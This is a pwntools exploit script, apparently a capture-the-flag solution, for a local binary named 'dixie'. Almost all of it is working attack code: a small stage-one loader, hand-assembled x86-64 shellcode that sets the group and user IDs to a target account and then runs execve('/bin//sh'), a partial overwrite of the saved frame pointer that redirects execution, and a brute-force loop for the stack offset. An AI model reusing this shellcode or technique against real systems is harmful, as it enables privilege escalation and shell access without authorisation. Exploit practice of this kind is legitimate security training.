from pwn import *

context.terminal = ["tmux", "splitw", "-v"]
name = "./dixie"
exe = context.binary = ELF(name, checksec=False)


loader = b"\x31\xff\x48\x89\xe6\x31\xc0\xb2\xff\x0f\x05\xff\xe4"

sc  = b"\x48\x31\xff\x66\xbf\xfd\x03"                  # xor rdi,rdi ; mov di,0x3fd (1021 gid)
sc += b"\x48\x89\xfe\x48\x89\xfa"                      # rsi=rdi ; rdx=rdi
sc += b"\x48\x31\xc0\xb0\x77\x0f\x05"                  # xor rax,rax ; al=119 setresgid ; syscall
sc += b"\x48\x31\xff\x66\xbf\xfb\x03"                  # xor rdi,rdi ; mov di,0x3fb (1019 uid)
sc += b"\x48\x89\xfe\x48\x89\xfa"                      # rsi=rdi ; rdx=rdi
sc += b"\x48\x31\xc0\xb0\x75\x0f\x05"                  # xor rax,rax ; al=117 setresuid ; syscall
sc += b"\x48\x31\xd2\x52"                              # rdx=0 ; push 0
sc += b"\x48\xbb\x2f\x62\x69\x6e\x2f\x2f\x73\x68\x53"  # /bin//sh ; push
sc += b"\x48\x89\xe7\x52\x57\x48\x89\xe6"              # rdi=rsp ; push0 ; push rdi ; rsi=rsp
sc += b"\x48\x31\xc0\xb0\x3b\x0f\x05"                  # rax=59 execve ; syscall

if (args.GDB):
	p = gdb.debug(name,
	'''
	b * 0x0000000000401595
	c
	x/20gx $rsp
	'''
	)
else:
	p = process(name)

# The printf function after dump_record can leak address of rbp-10;

def	leak(p, guess):
	p.send(b"TTTT" + b"A"*60 + p8(guess))
	try:
#		line = p.recvline_contains(b"\x43\x15\x40", timeout=1)
		line = p.recvline_contains(b"closed", timeout=1)
		print(line)
		fount = True
	except EOFError:
		found = False
	p.close

def	brute():
	for i in range(0, 255, 8):
		print("\n", hex(i), "\n")
		p = process(name)
		leak(p, i)

def	working():
	loader_len = len(loader)
	p.send(b"A"*64 + b"\x40")
	p.send(p64(0x7fffffffe260) + loader + b"C"* (56 - loader_len) + b"\x58" + b"\n")
	p.send(sc)
	p.interactive()

def	normal():
	loader_len = len(loader)
	p.send(p64(0x7fffffffe248) + loader + b"C"* (56 - loader_len) + b"\x38" + b"\n")
	p.send(sc)
	p.interactive()

if (args.GDB):
	normal()
elif (args.B):
	brute()
else:
	normal()
